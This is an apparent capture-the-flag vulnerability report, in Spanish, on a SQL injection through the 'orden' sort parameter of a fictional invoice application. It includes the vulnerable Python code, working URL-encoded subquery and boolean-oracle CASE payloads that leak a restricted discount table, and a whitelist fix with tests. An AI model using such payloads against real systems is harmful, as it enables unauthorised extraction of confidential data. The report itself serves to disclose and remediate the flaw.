# Reto 59 · CÓDIGO · «Cuentas en orden: Cartera Zampoña» (46 pts) — Reporte #283

- **Evento:** CTF Noche Bug-ena de VDP.DO · Grupo AREPATECH
- **Reto / cid:** 59 / 73 (CÓDIGO, 46 pts)
- **Reporte:** #283 · REPORTE ACEPTADO · BUENO (80 %)
- **Enviado por:** Daniel (@nosedimetuxd) · 23 dic 2026, 01:41:51 GMT-5
- **Estado:** Resuelto por el grupo (puntos canjeados)

> **Veredicto de Meow-Meow:** El reporte se aceptó.

---
# Cuentas en orden: Cartera Zampoña

## Resumen

En `zampona/consultas.py`, la función `facturas()` (línea `25`) construye la cláusula `ORDER BY` interpolando directamente el parámetro `orden` mediante un `f-string` cuando no está en el diccionario `COLUMNAS` (`columna = COLUMNAS.get(orden, orden)`, líneas `5` y `41–43`), tras el cambio de la versión `3.2.0` para permitir ordenar por `estado`. Aunque `lucia` tiene bloqueado `/acuerdos` (`HTTP 403` en `zampona/web.py:25-26`), puede inyectar una subconsulta SQL en `GET /facturas?orden=...` (atendido en `zampona/web.py:21`) sobre la tabla `acuerdos` para ordenar sus facturas por `descuento_maximo` y extraer mediante un oráculo booleano el porcentaje exacto de rebaja máxima de cada factura (p. ej. `40 %` para la factura `1041`, `Vivero Hoja Ancha`), vulnerando la regla «Una asesora solo conoce sus facturas. Los acuerdos los conoce la coordinación».

## Pasos para reproducir

Base: repositorio `zampona-cartera/` (versión `3.2.1`), ejecutado en un directorio temporal con la cuenta `lucia`.

1. **Punto vulnerable en el código**:
  - `zampona/web.py`, función `atender()` (líneas `17–21`): recibe `orden` en `GET /facturas` y lo pasa a `consultas.facturas(con, persona["usuaria"], **filtros)`.
  - `zampona/consultas.py`, `COLUMNAS` (línea `5`) y `facturas()` (líneas `41–43`):
    ```python
    COLUMNAS = {"numero": "id", "cliente": "cliente COLLATE NOCASE", "saldo": "saldo", "vence": "vence"}
    ...
    columna = COLUMNAS.get(orden, orden)
    sql = (f"SELECT id, cliente, saldo, vence, estado FROM facturas WHERE {' AND '.join(condiciones)} "
           f"ORDER BY {columna} {SENTIDOS[sentido]}, id LIMIT ? OFFSET ?")
    ```

  Si `orden` no es una clave de `COLUMNAS`, se inserta sin lista blanca en `ORDER BY`.

2. **Inicializar la base temporal y confirmar el bloqueo normal en `/acuerdos`**:
  ```sh
  T="$(mktemp -d)"
  python3 -m zampona iniciar --base "$T/cartera.db"
  python3 -m zampona pedir --base "$T/cartera.db" --usuaria lucia '/acuerdos'
  ```

Salida:
  ```text
  HTTP 403
  Los acuerdos son de la coordinación
  ```

3. **Ordenar las 6 facturas de Lucía directamente por `descuento_maximo` desde `acuerdos`**:
  ```sh
  python3 -m zampona pedir --base "$T/cartera.db" --usuaria lucia '/facturas?orden=(SELECT%20descuento_maximo%20FROM%20acuerdos%20WHERE%20factura=id)'
  ```

Salida:
  ```text
  HTTP 200
       1046  Transportes La Loma      8930000  2026-12-30             al_dia
       1053  Imprenta Dos Tintas      5120000  2027-01-15             al_dia
       1038  Modistería El Dedal      1240000  2026-10-05             vencida
       1042  Panadería Trigal         2610000  2026-09-28             en_acuerdo
       1049  Heladería Copo            745000  2026-11-20             vencida
       1041  Vivero Hoja Ancha        3875000  2026-11-12             vencida
  (6 filas)
  ```

Quedan ordenadas de menor a mayor descuento (`1046 < 1053 < 1038 < 1042 < 1049 < 1041`).
4. **Extraer el valor exacto de `descuento_maximo` mediante oráculo booleano en `ORDER BY`** (por ejemplo para `1041`, donde `>= 40` la mueve a la primera fila y `>= 41` la deja en su posición por `id`):
  ```sh
  python3 -m zampona pedir --base "$T/cartera.db" --usuaria lucia '/facturas?orden=CASE%20WHEN%20id=1041%20AND%20(SELECT%20descuento_maximo%20FROM%20acuerdos%20WHERE%20factura=1041)%3E=40%20THEN%200%20ELSE%201%20END'
  ```

Salida (`1041` sube al primer lugar → `descuento_maximo >= 40`):
  ```text
  HTTP 200
       1041  Vivero Hoja Ancha        3875000  2026-11-12             vencida
       1038  Modistería El Dedal      1240000  2026-10-05             vencida
       1042  Panadería Trigal         2610000  2026-09-28             en_acuerdo
       1046  Transportes La Loma      8930000  2026-12-30             al_dia
       1049  Heladería Copo            745000  2026-11-20             vencida
       1053  Imprenta Dos Tintas      5120000  2027-01-15             al_dia
  (6 filas)
  ```

Con `>= 41`:
  ```sh
  python3 -m zampona pedir --base "$T/cartera.db" --usuaria lucia '/facturas?orden=CASE%20WHEN%20id=1041%20AND%20(SELECT%20descuento_maximo%20FROM%20acuerdos%20WHERE%20factura=1041)%3E=41%20THEN%200%20ELSE%201%20END'
  ```

Salida (`1038` vuelve al primer lugar → `descuento_maximo < 41`, por lo que es exactamente **`40 %`**, coincidiendo con `datos/cartera.sql` línea 25):
  ```text
  HTTP 200
       1038  Modistería El Dedal      1240000  2026-10-05             vencida
       1041  Vivero Hoja Ancha        3875000  2026-11-12             vencida
       1042  Panadería Trigal         2610000  2026-09-28             en_acuerdo
       1046  Transportes La Loma      8930000  2026-12-30             al_dia
       1049  Heladería Copo            745000  2026-11-20             vencida
       1053  Imprenta Dos Tintas      5120000  2027-01-15             al_dia
  (6 filas)
  ```

Del mismo modo se puede extraer el `descuento_maximo` y la `nota` de cualquier factura (incluso de otras asesoras como `ramiro`).

## Impacto

- **Filtración confidencial de `acuerdos`**: una asesora sin permisos en `/acuerdos` puede inferir con pocas peticiones (p. ej. búsqueda binaria sobre `0..100`) el `descuento_maximo` exacto y el texto de `nota` de cualquier factura, rompiendo el aislamiento de negocio y generando pérdidas económicas si la cifra llega a los deudores.
- **Evasión del aislamiento entre asesoras**: mediante subconsultas en `orden`, también puede extraer datos de facturas pertenecientes a otras asesoras (`ramiro`).

## Remediación sugerida

- **Causa principal (lista blanca estricta en `zampona/consultas.py`)**:
  1. Incluir `"estado": "estado"` explícitamente en `COLUMNAS` (línea `5`).
  2. Reemplazar `columna = COLUMNAS.get(orden, orden)` (línea `41`) por una validación estricta contra `COLUMNAS`:
    ```python
    if orden not in COLUMNAS:
        raise ConsultaInvalida("La lista no se puede ordenar así")
    columna = COLUMNAS[orden]
    ```

  De esta forma solo se interpolan cadenas fijas definidas en el código, nunca entrada del usuario.

- **Cómo comprobar que el arreglo funciona sin dañar lo que hoy sirve**:
  1. Ejecutar `python3 -m unittest -v` para confirmar que los 7 tests actuales en `tests/test_cartera.py` pasan intactos (en particular `test_ordenar` con `orden=estado`, `saldo`, `cliente`, `numero`, y `test_orden_que_no_existe` con `orden=color`).
  2. Agregar en `tests/test_cartera.py` una prueba que verifique que las subconsultas/expresiones en `orden` (como `/facturas?orden=(SELECT%20descuento_maximo%20FROM%20acuerdos%20WHERE%20factura=id)` y `/facturas?orden=CASE%20WHEN%201=1%20THEN%200%20ELSE%201%20END`) devuelven `HTTP 400`.

## Referencias

- OWASP Top 10 (2021) – A03:2021 Injection.
- CWE-89: Improper Neutralization of Special Elements used in an SQL Command ('SQL Injection').
